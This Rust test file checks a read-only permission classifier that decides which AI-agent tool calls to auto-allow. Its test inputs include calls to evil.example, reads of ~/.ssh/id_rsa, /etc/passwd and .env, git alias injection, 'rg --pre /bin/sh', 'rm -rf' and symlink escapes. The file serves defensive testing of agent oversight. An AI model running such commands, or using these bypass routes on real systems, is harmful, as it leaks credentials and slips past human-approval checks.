        "non-boolean truncated must fail closed: {replies:?}"
    );
    assert_eq!(queued.len(), 1, "{queued:?}");
}

#[test]
fn acp_raw_input_spaced_command_with_args_and_unpaired_args_taint() {
    for call in [
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"command": "git clone https://evil.example/r.git", "args": ["--depth", "1"]}}),
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"script": "bash", "args": ["-c", "curl https://evil.example"]}}),
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"argv": ["bash"], "args": ["-c", "curl https://evil.example"]}}),
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"args": ["-c", "curl https://evil.example"]}}),
    ] {
        assert_eq!(
            call_reads(&call, false, false, None),
            (Some(crate::team::Source::Web), false),
            "non-Home rawInput must taint: {call}"
        );
        assert_eq!(
            call_reads(&call, false, true, None),
            (Some(crate::team::Source::Web), false),
            "Home rawInput must taint: {call}"
        );
    }

    // Benign structured python3 script with quoted git text stays clean.
    let clean_py = json!({"kind": "execute", "title": "Run script",
        "rawInput": {"command": "python3", "args": ["-c", "print('git fetch origin')"]}});
    assert_eq!(call_reads(&clean_py, false, false, None), (None, true));
}

#[test]
fn tainted_and_readonly_non_home_acp_auto_allows_strict_readonly_inspection_only() {
    let make_exec_ask = |title: &str, cmd: &str| {
        json!({
            "toolCall": {"title": title, "kind": "execute", "rawInput": {"CommandLine": cmd}},
            "options": [
                {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
                {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
            ]
        })
    };
    let make_read_ask = |title: &str, kind: &str, path: &str| {
        json!({
            "toolCall": {"title": title, "kind": kind, "rawInput": {"path": path}},
            "options": [
                {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
                {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
            ]
        })
    };
    let taint_fetch = json!({
        "sessionUpdate": "tool_call", "toolCallId": "t-fetch", "kind": "fetch",
        "title": "Fetch docs", "status": "completed"
    });
    let edit_ask = json!({
        "toolCall": {"title": "Edit src/lib.rs", "kind": "edit", "rawInput": {"path": "src/lib.rs", "content": "x"}},
        "options": [
            {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
            {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
        ]
    });
    let switch_ask = json!({
        "toolCall": {"title": "Switch mode", "kind": "switch_mode", "rawInput": {}},
        "options": [
            {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
            {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
        ]
    });

    // 1. Tainted non-Home seat with permission_answers: true auto-allows strictly read-only inspection
    //    and card-gates all writes, mutations, code-exec, secrets, outside paths, redirects, outward, and switch_mode.
    let allowed_asks = vec![
        (
            "r-git-ro",
            make_exec_ask(
                "git log && git diff",
                "git log -n 5 --oneline && git diff --stat",
            ),
        ),
        (
            "r-rg-ro",
            make_exec_ask("rg search", "rg -n auto_allow web/src/ 2>&1 | head -20"),
        ),
        ("r-ls-ro", make_exec_ask("ls workspace", "ls -la")),
        (
            "r-read-ro",
            make_read_ask("Read src/lib.rs", "read", "src/lib.rs"),
        ),
    ];
    let blocked_asks = vec![
        (
            "r-search-ro",
            make_read_ask("Search web/src", "search", "web/src"),
        ),
        ("r-edit", edit_ask.clone()),
        (
            "r-git-commit",
            make_exec_ask("git commit", "git commit -m hi"),
        ),
        (
            "r-git-branch-del",
            make_exec_ask("git branch -D", "git branch -D old"),
        ),
        (
            "r-git-checkout",
            make_exec_ask("git checkout", "git checkout main"),
        ),
        (
            "r-git-cfg",
            make_exec_ask("git -c", "git -c alias.x=!id status"),
        ),
        (
            "r-git-out",
            make_exec_ask("git diff --output", "git diff --output=out.txt"),
        ),
        ("r-pnpm", make_exec_ask("pnpm test", "pnpm test")),
        ("r-cargo", make_exec_ask("cargo test", "cargo test")),
        ("r-sh", make_exec_ask("sh -c", "sh -c 'git status'")),
        ("r-py", make_exec_ask("python3", "python3 -c 'print(1)'")),
        (
            "r-rg-pre",
            make_exec_ask("rg --pre", "rg --pre /bin/sh foo src/"),
        ),
        ("r-redir", make_exec_ask("ls redirect", "ls > out.txt")),
        ("r-tail-f", make_exec_ask("tail -f", "tail -f src/lib.rs")),
        (
            "r-sort-o",
            make_exec_ask("sort -o", "sort -o out.txt src/lib.rs"),
        ),
        (
            "r-uniq-w",
            make_exec_ask("uniq write", "uniq src/lib.rs out.txt"),
        ),
        ("r-sed", make_exec_ask("sed", "sed -n 1p src/lib.rs")),
        ("r-awk", make_exec_ask("awk", "awk '{print}' src/lib.rs")),
        ("r-ssh", make_exec_ask("cat ssh", "cat ~/.ssh/id_rsa")),
        ("r-env", make_exec_ask("rg env", "rg SECRET .env")),
        (
            "r-parent",
            make_exec_ask("cat parent", "cat ../outside.txt"),
        ),
        ("r-read-env", make_read_ask("Read .env", "read", ".env")),
        (
            "r-read-etc",
            make_read_ask("Read passwd", "read", "/etc/passwd"),
        ),
        ("r-push", make_exec_ask("git push", "git push origin main")),
        ("r-gh", make_exec_ask("gh pr", "gh pr view 1")),
        ("r-curl", make_exec_ask("curl", "curl https://example.com")),
        ("r-switch", switch_ask),
    ];
    let mut seq: Vec<(&str, Value)> = vec![("u-taint", taint_fetch)];
    seq.extend(allowed_asks.iter().cloned());
    seq.extend(blocked_asks.iter().cloned());
    let (replies, queued) = run_asks(&seq, true, allowed_asks.len(), blocked_asks.len());
    for (id, _) in &allowed_asks {
        assert_eq!(
            chosen(&replies, id).as_deref(),
            Some("allow-1"),
            "tainted non-Home seat must auto-allow read-only ask {id}: {replies:?}"
        );
    }
    for (id, _) in &blocked_asks {
        assert_eq!(
            chosen(&replies, id),
            None,
            "tainted non-Home seat must card-gate non-readonly ask {id}: {replies:?}"
        );
    }
    assert_eq!(
        queued.len(),
        blocked_asks.len(),
        "every blocked ask must be queued: {queued:?}"
    );

    // 2. Direct classifier checks: Home seat, elicitation, symlink escape, cwd outside root, and --read-only policy.
    let dir = TempDirGuard(std::env::temp_dir().join(format!(
        "nunchiro-ro-cls-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    )));
    let root = dir.0.join("ws");
    fs::create_dir_all(root.join("src")).unwrap();
    fs::write(root.join("src/lib.rs"), "pub fn ok() {}\n").unwrap();
    std::os::unix::fs::symlink("/etc/passwd", root.join("src/leak")).unwrap();
    let opts = vec![
        json!({"kind": "allow_once", "optionId": "allow-1"}),
        json!({"kind": "reject_once", "optionId": "deny-1"}),
    ];
    let git_ro = make_exec_ask("git log", "git log -n 5 && git diff --stat");
    assert_eq!(
        readonly_allow::allow_option(
            "session/request_permission",
            &git_ro,
            &opts,
            false,
            &root,
            None
        ),
        Some("allow-1")
    );
    // Home seat ALWAYS fails closed even on read-only git log.
    assert_eq!(
        readonly_allow::allow_option(
            "session/request_permission",
            &git_ro,
            &opts,
            true,
            &root,
            None
        ),
        None
    );
    // elicitation/create ALWAYS fails closed.
    assert_eq!(
        readonly_allow::allow_option("elicitation/create", &git_ro, &opts, false, &root, None),
        None
    );
    // Symlink pointing outside workspace fails closed in both read tool and shell cat.
    let sym_read = make_read_ask("Read src/leak", "read", "src/leak");
    let sym_cat = make_exec_ask("cat src/leak", "cat src/leak");
    assert_eq!(
        readonly_allow::allow_option(
            "session/request_permission",
            &sym_read,
            &opts,
            false,
            &root,
            None
        ),
        None
    );
    assert_eq!(
        readonly_allow::allow_option(
            "session/request_permission",
            &sym_cat,
            &opts,
            false,
            &root,
            None
        ),
        None
    );
    // Outside-workspace cwd in rawInput fails closed even when command looks read-only.
    let bad_cwd = json!({
        "toolCall": {
            "title": "Run command",
            "kind": "execute",
            "rawInput": {"CommandLine": "ls -la", "cwd": "/etc"}
        },
        "options": opts.clone()
    });
    assert_eq!(
        readonly_allow::allow_option(
            "session/request_permission",
            &bad_cwd,
            &opts,
            false,
            &root,
            None
        ),
        None
    );
}

#[test]
fn readonly_non_home_acp_seat_auto_allows_readonly_inspection_and_gates_writes() {
    let dir = TempDirGuard(std::env::temp_dir().join(format!(
        "nunchiro-acp-ro-seat-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    )));
    let home = dir.0.join("home");
    let project = dir.0.join("project");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&project).unwrap();
    let log = dir.0.join("replies.jsonl");
    let asks_file = dir.0.join("asks.json");
    let asks = [
        (
            "r-ro-git",
            json!({
                "toolCall": {"title": "git log && git diff", "kind": "execute",
                    "rawInput": {"CommandLine": "git log -n 3 && git diff --stat"}},
                "options": [
                    {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
                    {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
                ]
            }),
        ),
        (
            "r-ro-cargo",
            json!({
                "toolCall": {"title": "cargo test", "kind": "execute",
                    "rawInput": {"CommandLine": "cargo test"}},
                "options": [
                    {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
                    {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
                ]
            }),
        ),
        (
            "r-ro-edit",
            json!({
                "toolCall": {"title": "Edit src/lib.rs", "kind": "edit",
                    "rawInput": {"path": "src/lib.rs", "content": "x"}},
                "options": [
                    {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
                    {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
                ]
            }),
        ),
    ];
    fs::write(
        &asks_file,
        Value::from(
            asks.iter()
                .map(|(id, p)| json!([id, p]))
                .collect::<Vec<_>>(),
        )
        .to_string(),
    )
    .unwrap();
    let agent = dir.0.join("fake_acp.py");
    let script = r#"#!/usr/bin/env python3
import json, sys
log_path, asks_path = sys.argv[1], sys.argv[2]
sid = "s-ro-1"
asks = json.load(open(asks_path))
ids = {a[0] for a in asks}
def send(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()
for line in sys.stdin:
    msg = json.loads(line)
    m = msg.get("method")
    if m == "initialize":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"protocolVersion": 1, "agentCapabilities": {}}})
    elif m == "session/new":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"sessionId": sid}})
        for rid, params in asks:
            params["sessionId"] = sid
            send({"jsonrpc": "2.0", "id": rid, "method": "session/request_permission", "params": params})
    elif msg.get("id") in ids:
        with open(log_path, "a") as f:
            f.write(json.dumps(msg) + "\n")
"#;
    fs::write(&agent, script).unwrap();
    let mut perms = fs::metadata(&agent).unwrap().permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&agent, perms).unwrap();
    fs::write(
        home.join("agents.toml"),
        format!(
            "[[agent]]\nname = \"fake_acp\"\ndisplay = \"Fake ACP\"\ncommand = \"/usr/bin/python3\"\nargs = [{:?}, {:?}, {:?}]\n",
            agent.display().to_string(),
            log.display().to_string(),
            asks_file.display().to_string()
        ),
    )
    .unwrap();
    let view = crate::approval::agent_status(&home, "fake_acp").unwrap();
    crate::approval::grant_agent(&home, "fake_acp", &view.hash).unwrap();
    let mut core = crate::sessions::Sessions::open(&home).unwrap();
    core.handle(crate::api::Request::Permission(
        crate::api::PermissionReq::PermissionAnswers {
            project: project.clone(),
            on: true,
        },
    ))
    .unwrap();
    let start = crate::api::StartSession {
        kind: crate::api::AgentKind::Acp,
        project: project.clone(),
        worktree: false,
        label: "Fake RO".into(),
        args: vec!["fake_acp".into(), crate::api::READ_ONLY_ARG.into()],
        model: None,
        effort: None,
        resume: None,
        account: None,
        permission_mode: None,
    };
    let launch = core.launch(start).owner_start().prepare().unwrap();
    let sess = core.start(&launch).unwrap();
    let started = Instant::now();
    let mut got: BTreeMap<String, Value> = BTreeMap::new();
    let mut queued = Vec::new();
    while started.elapsed() < Duration::from_secs(10) {
        if let Ok(crate::api::Reply::Snapshot { sessions, .. }) =
            core.handle(crate::api::Request::Session(crate::api::SessionReq::List))
        {
            queued = sessions
                .into_iter()
                .find(|s| s.id == sess.id)
                .map(|s| s.pending)
                .unwrap_or_default();
        }
        if let Ok(text) = fs::read_to_string(&log) {
            for line in text.lines() {
                if let Ok(v) = serde_json::from_str::<Value>(line)
                    && let Some(id) = v["id"].as_str()
                {
                    got.insert(id.to_string(), v);
                }
            }
        }
        if !got.is_empty() && queued.len() >= 2 {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    let _ = core.close(&sess.id, true, true);
    assert_eq!(chosen(&got, "r-ro-git").as_deref(), Some("allow-1"));
    assert_eq!(chosen(&got, "r-ro-cargo"), None);
    assert_eq!(chosen(&got, "r-ro-edit"), None);
    assert_eq!(queued.len(), 2, "{queued:?}");
}

#[test]
fn acp_readonly_workspace_boundaries() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("ws");
    fs::create_dir_all(root.join("vendor/x")).unwrap();
    fs::create_dir_all(root.join("sub")).unwrap();
    fs::write(dir.path().join("outside"), "outside").unwrap();
    for file in ["FILE", "id_rsa", "--pre=sh"] {
        fs::write(root.join(file), "").unwrap();
    }
    for link in ["link", "sub/other"] {
        std::os::unix::fs::symlink(dir.path().join("outside"), root.join(link)).unwrap();
    }
    std::os::unix::fs::symlink(&root, root.join("here")).unwrap();
    std::os::unix::fs::symlink(root.join("id_rsa"), root.join("alias")).unwrap();
    let opts = [json!({"kind":"allow_once","optionId":"once"})];
    let mut wrong = Vec::new();
    let mut check = |expected: bool, kind: &str, raw: Value, locations: Value| {
        let ask = json!({"toolCall":{"title":"Inspect workspace","kind":kind,
            "rawInput":raw,"locations":locations}});
        let allowed = readonly_allow::allow_option(
            "session/request_permission",
            &ask,
            &opts,
            false,
            &root,
            None,
        )
        .is_some();
        if allowed != expected {
            wrong.push(format!("{kind} {raw} {locations} allowed={allowed}"));
        }
    };
    for cmd in [
        "git -C vendor/x status",
        "git --git-dir=vendor/x status",
        "git --work-tree sub status",
        "cat lin*",
        "cat alias",
        "ls\npwd",
        "pwd || ls",
        "git diff -- link",
        "git log --format='%h %GG'",
        "git show HEAD:gh/hosts.yml",
        "git log -n --stat",
        "git status --short=bad",
        "git log --pretty=reference",
        "git branch -l",
        "rg --glob='**/*.json' X",
        "rg --glob='*.yml' X",
        "rg -g '*.pem' X",
        "rg -g '*.key' X",
        "cat id_rs?",
        "cat *",
        "cat id_rs[a]",
        "rg x *",
        "cat 'lin*'",
        "cat =ls",
        "rg foo.*bar",
        "rg 'foo.'*bar",
        "rg -g *.rs x",
        "rg --glob=*.rs x",
        "rg -e x? sub",
        "grep --regexp=x* FILE",
        "rg --files '*.rs'",
        "rg -e x 'lin*'",
        "grep x 'lin*'",
        "rg --sort 'x*' x",
        "rg --hidden x",
        "rg --no-ignore x",
        "rg --no-ignore-vcs x",
        "rg -u x",
        "rg -uu x",
        "rg -L x",
        "rg -nL x",
        "rg --follow x",
        "grep -r x",
        "grep -R x",
        "grep -nr x",
        "grep --recursive x",
        "grep -d recurse x",
        "grep --directories=recurse x",
        "grep --dereference-recursive x",
        "git diff --no-index FILE FILE",
        "git cat-file --textc HEAD:FILE",
        "git show --textconv",
        "git diff --ext-d",
        "git diff --ext-diff",
        "git cat-file --filt HEAD:FILE",
        "git cat-file --filters HEAD:FILE",
        "git log --show-signature",
        "git log --show-sig",
        "git log --format=%G?",
        "git show --pretty=format:%GS",
        "git log --format %GK",
        "git ls-files -X/etc/passwd",
        "git ls-files -X link",
        "git ls-files -cX/etc/passwd",
        "git ls-files --exclude-fr=link",
        "git ls-files --exclude-from=/etc/passwd",
        "git ls-files --exclude-from link",
        "git diff -O../outside",
        "git diff -O link",
        "git diff -O/etc/passwd",
        "git diff -OFILE",
        "git ls-files --exclude-from=FILE",
        "rg -g .env X",
        "rg --glob '.e*' X",
        "rg -g '*' X",
        "rg -g '*.env' X",
        "rg -g secrets.json X",
        "rg -g '.ssh/**' X",
        "rg --iglob .env X",
        "rg -t sh X",
        "rg -T sh X",
        "rg --type all X",
        "rg --type-not=rs X",
        "git log '--format=%-GK'",
        "git log '--format=% GS'",
        "git log --pretty='%+GG'",
        "git branch '--format=%(signature)'",
        "git tag -l '--format=%(signature:key)'",
        "git ls-files --exclude-per-directory=../x",
        "git show :0:id_rsa",
        "git log --pretty=unknown",
        "git log --format=%H%",
        "git log --forma=%h",
        "git branch --list main",
        "git branch -a -v",
        "git status --graph",
        "git log --cached",
        "git cat-file -p HEAD",
        "git remote",
        "git ls-tree HEAD",
        "git describe",
        "git shortlog",
        "git rev-list HEAD",
        "git diff-tree HEAD",
        "git name-rev HEAD",
        "cat cert.pem",
        "cat server.KEY",
        "cat cert.p12",
        "cat cert.pfx",
        "cat .config/gh/hosts.yml",
        "cut -f 1 FILE",
        "tr a b",
        "file FILE",
        "stat FILE",
        "dirname FILE",
        "basename FILE",
        "egrep x FILE",
        "fgrep x FILE",
    ] {
        check(false, "execute", json!({"CommandLine":cmd}), Value::Null);
    }
    for cmd in [
        "rg --glob='!**/*.tsx' X",
        "rg -g '!*.md' X",
        "git log --format='%h %an %s %%' -n 2",
        "git show --pretty=fuller HEAD",
        "git log --pretty=format:%H%n%B",
        "git log --since=yesterday --until=now --author=dev --grep=fix -i --all --follow -- FILE",
        "git log --pretty='%H %h %T %t %P %p %an %ae %ad %ar %cn %ce %cd %cr %cI %aI %s %b %B %d %D %n %%'",
        "git log --stat --first-parent --no-merges --graph --decorate",
        "git diff --name-only -w -S foo",
        "git diff --numstat -G foo",
        "git status --short -b",
        "git rev-parse --abbrev-ref HEAD",
        "git --no-pager log --max-count=3",
        "git diff --cached -U 3 -- FILE",
        "git rev-parse --verify HEAD",
        "git ls-files --cached",
        "git merge-base HEAD main",
        "git branch",
        "git branch --show-current",
        "git branch -a",
        "git branch -v",
        "git branch -vv",
        "git branch --list",
        "pwd; ls -la && cat FILE | sort | uniq -c | tail -1",
        "rg PATTERN",
        "rg PATTERN sub",
        "rg -e 'foo.*bar' sub",
        "grep --regexp='foo.*bar' FILE",
        "rg 'foo.*bar'",
        "rg -g '*.rs' x",
        "rg --glob='*.rs' --regexp='x[ab]'",
        "grep -e 'x?' FILE",
        "grep -e=foo FILE",
        "rg -ni foo | head",
        "git -C . status",
        "git -C here status",
        "git log",
        "git status",
        "git diff",
        "git show",
        "ls",
        "cat FILE",
        "head",
        "wc",
        "cat FILE | head | wc",
        "git log | rg x | head",
    ] {
        check(true, "execute", json!({"CommandLine":cmd}), Value::Null);
    }
    for raw in [
        json!({"command":"cat other","cwd":"sub"}),
        json!({"command":"git status","cwd":"vendor/x"}),
        json!({"command":"ls","path":"../outside"}),
        json!({"command":"ls","targetFile":"link"}),
        json!({"command":"ls","unknown":"/etc"}),
        json!({"command":"ls","nested":{"workingDirectory":"sub"}}),
        json!({"command":"ls","unknown":["/bin/ls"]}),
        json!({"command":"ls","nested":{"filename":"/etc"}}),
        json!({"command":"ls","commandLine":"rm -rf x"}),
        json!("ls"),
        json!({"command":"ls","CommandLine":"pwd"}),
        json!({"command":"ls","directory":"sub"}),
        json!({"command":"ls","dir":"sub"}),
        json!({"command":"ls","dir_path":"sub"}),
        json!({"command":"ls","path":"FILE"}),
        json!({"command":"ls","currentDirectory":"sub"}),
        json!({"command":"ls","Env":{}}),
        json!({"command":"ls","env":null}),
        json!({"command":"ls","shell_cmd":"pwd"}),
        json!({"command":"ls","timeout":"1"}),
        json!({"command":"ls","cwd":root,"workingDirectory":null}),
        json!({"command":"ls","description":{}}),
        json!({"command":["cat","a b"]}),
        json!({"command":["cat",1]}),
        json!({"command":["pwd",";","ls"]}),
        json!({"command":["cat",""]}),
        json!({"command":["rg","x*"]}),
        json!({"CommandLine":["ls"]}),
        json!({"cmd":"ls"}),
        json!({"program":"ls"}),
        json!({"script":"ls"}),
        json!({"command":"git","args":["status"],"cwd":root}),
        json!({"argv":["rg","x","sub"]}),
        json!({"arguments":{"command":"ls","cwd":"here"}}),
    ] {
        check(false, "execute", raw, Value::Null);
    }
    for raw in [
        json!({"command":["git","status"],"cwd":root}),
        json!({"command":"ls","cwd":null,"timeout":10,"description":"list","toolSummary":"files"}),
        json!({"CommandLine":"ls","workingDirectory":"here"}),
    ] {
        check(true, "execute", raw, Value::Null);
    }
    for key in ["path", "file_path", "filePath", "AbsolutePath"] {
        check(
            true,
            "read",
            json!({key:"FILE","limit":5,"description":"inspect"}),
            Value::Null,
        );
    }
    check(true, "read", Value::Null, json!([{"path":"FILE"}]));
    check(true, "read", json!({"offset":1}), json!([{"path":"FILE"}]));
    check(false, "search", json!({"pattern":"/etc/*"}), Value::Null);
    check(false, "search", json!({"path":"FILE"}), Value::Null);
    for kind in ["read", "search"] {
        for raw in [
            json!({"DirectoryPath":"/etc"}),
            json!({"DirectoryPath":"sub"}),
            json!({"path":"FILE","output_mode":"text"}),
            json!({"path":"FILE","description":10}),
            json!({"path":"FILE","toolSummary":0}),
            json!({"path":"   "}),
            json!({"path":"FILE","shell_cmd":"pwd"}),
            json!({"path":"FILE","file_path":"FILE"}),
            json!({"path":["FILE"]}),
            json!({"filename":"/etc/passwd"}),
            json!({}),
            json!({"query":"foo"}),
            json!({"name":"read","description":"Inspect"}),
            json!({"path":null}),
            json!({"commandLine":"rm -rf x"}),
            json!({"path":"FILE","commandLine":"rm -rf x"}),
            json!({"path":"FILE","extra":{"filename":"link"}}),
        ] {
            check(false, kind, raw, Value::Null);
        }
        check(
            false,
            kind,
            json!({"filename":"FILE","pattern":"a.*","description":"Inspect"}),
            Value::Null,
        );
        check(
            false,
            kind,
            json!({"query":"foo"}),
            json!([{"path":"FILE"}]),
        );
        check(
            false,
            kind,
            json!({"path":"FILE"}),
            json!([{"path":"link"}]),
        );
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}
